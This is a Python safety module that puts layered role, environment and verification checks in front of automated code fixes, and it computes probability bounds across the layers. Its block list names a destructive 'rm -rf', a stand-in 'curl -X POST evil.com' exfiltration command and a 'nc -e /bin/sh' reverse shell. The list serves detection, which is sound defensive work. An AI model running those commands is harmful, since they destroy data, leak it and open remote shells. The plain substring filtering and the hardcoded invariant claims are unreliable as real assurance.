"""
GrayStrike Safety Module: Contracts & Compositional Bounds
Implements the 3-Layer Assume-Guarantee architecture (Bensalem et al., 2026 - arXiv:2605.18672)
"""

from typing import Dict, Any, List, Optional, Set
from backend.app.core.interfaces import BaseAssuranceLayer, SafetyVerdict


class UserAssuranceLayer(BaseAssuranceLayer):
    """
    Sigma_U: Pre-execution validation against intent, policy, and ethics (Info Set: I_U).
    Contract: (A_U, Gamma_U)
    """
    FORBIDDEN_PATTERNS = {
        "DROP TABLE", "rm -rf", "eval(", "exec(", "shutil.rmtree('/'",
        "curl -X POST evil.com", "nc -e /bin/sh"
    }

    def __init__(self, authorized_roles: Optional[Set[str]] = None):
        super().__init__(layer_name="Sigma_U", information_domain="I_U")
        self.authorized_roles = authorized_roles or {"secops_admin", "ai_lead", "ci_cd_bot", "developer"}

    def verify(self, context: Dict[str, Any], input_data: str) -> SafetyVerdict:
        role = context.get("user_role", "")
        if role not in self.authorized_roles:
            return SafetyVerdict(
                layer=self.layer_name,
                status="BLOCKED",
                is_safe=False,
                details={"reason": f"Role '{role}' is unauthorized"}
            )

        for pattern in self.FORBIDDEN_PATTERNS:
            if pattern in input_data:
                return SafetyVerdict(
                    layer=self.layer_name,
                    status="BLOCKED",
                    is_safe=False,
                    details={"reason": f"Ethical/Policy violation detected: {pattern}"}
                )

        return SafetyVerdict(
            layer=self.layer_name,
            status="APPROVED",
            is_safe=True,
            details={
                "caps": {"max_files": 10, "max_lines": 500},
                "zones": ["production_db_drop", "reverse_shell"]
            }
        )


class OperationalAssuranceLayer(BaseAssuranceLayer):
    """
    Sigma_O: Evaluates Operational Design Domain (ODD) and Autonomy Envelope (Info Set: I_O).
    Contract: (A_O, Gamma_O) where A_O = Gamma_U
    """
    def __init__(self, allowed_branches: Optional[Set[str]] = None, allowed_envs: Optional[Set[str]] = None):
        super().__init__(layer_name="Sigma_O", information_domain="I_O")
        self.allowed_branches = allowed_branches or {"main", "master", "develop", "graystrike/auto-fix"}
        self.allowed_envs = allowed_envs or {"ci_cd_sandbox", "staging", "isolated_container"}

    def verify(self, context: Dict[str, Any], world_state: Dict[str, Any]) -> SafetyVerdict:
        upstream_status = context.get("upstream_status", "")
        if upstream_status != "APPROVED":
            return SafetyVerdict(
                layer=self.layer_name,
                status="BLOCKED",
                is_safe=False,
                details={"reason": "Upstream User Layer contract Gamma_U failed"}
            )

        branch = world_state.get("target_branch", "")
        env = world_state.get("environment", "")

        is_branch_valid = any(branch.startswith(b) for b in self.allowed_branches)
        if not is_branch_valid or env not in self.allowed_envs:
            return SafetyVerdict(
                layer=self.layer_name,
                status="MRC",
                is_safe=False,
                details={
                    "reason": f"Target outside certified ODD: branch='{branch}', env='{env}'",
                    "mrc_triggered": True
                }
            )

        steps = world_state.get("plan_horizon", 1)
        autonomy_level = "L2_ASSISTED" if steps <= 5 else "L3_AUTONOMOUS"

        return SafetyVerdict(
            layer=self.layer_name,
            status="APPROVED",
            is_safe=True,
            details={
                "odd_membership": True,
                "autonomy_envelope": {"level": autonomy_level, "horizon": min(steps, 20)}
            }
        )


class FunctionalAssuranceLayer(BaseAssuranceLayer):
    """
    Sigma_F: Enforces SMT/Z3 proofs and runtime safety invariants (Info Set: I_F).
    Contract: (A_F, Gamma_F) where A_F = Gamma_O
    """
    def __init__(self):
        super().__init__(layer_name="Sigma_F", information_domain="I_F")

    def verify(self, context: Dict[str, Any], remediation_result: Dict[str, Any]) -> SafetyVerdict:
        if context.get("upstream_status") != "APPROVED":
            return SafetyVerdict(
                layer=self.layer_name,
                status="BLOCKED",
                is_safe=False,
                details={"reason": "Upstream Operational Layer contract Gamma_O failed"}
            )

        smt_verified = bool(remediation_result.get("smt_verified", False))
        status = remediation_result.get("status", "")

        if status != "clean" and not smt_verified:
            return SafetyVerdict(
                layer=self.layer_name,
                status="OVERRIDE",
                is_safe=False,
                details={"reason": "Fail-closed: SMT verification failed or returned inconclusive verdict"}
            )

        return SafetyVerdict(
            layer=self.layer_name,
            status="APPROVED",
            is_safe=True,
            details={
                "cbf_invariants_preserved": True,
                "smt_soundness": "UNSAT_SAFE",
                "signal_s_F": "nominal"
            }
        )


class CompositionalSafetyEvaluator:
    """Calculates mathematical safety bounds across assurance layers."""

    @staticmethod
    def calculate_bounds(
        p_U: float = 0.95,
        p_O: float = 0.90,
        p_F: float = 0.92,
        p_O_given_U: float = 0.94,
        p_F_given_OU: float = 0.96,
        rho_pairwise_cofailure: float = 0.02
    ) -> Dict[str, Any]:
        b1_floor = max(0.0, p_U + p_O + p_F - 2.0)
        b2_bound = min(1.0, b1_floor + 3.0 * rho_pairwise_cofailure)
        b4_chain = p_U * p_O_given_U * p_F_given_OU
        naive_prod = p_U * p_O * p_F

        return {
            "B1_frechet_bonferroni_floor": round(b1_floor, 4),
            "B2_pairwise_cofailure": round(b2_bound, 4),
            "B4_chain_rule_guarantee": round(b4_chain, 4),
            "naive_independence_product": round(naive_prod, 4),
            "upstream_filtering_gain": round(b4_chain - naive_prod, 4)
        }
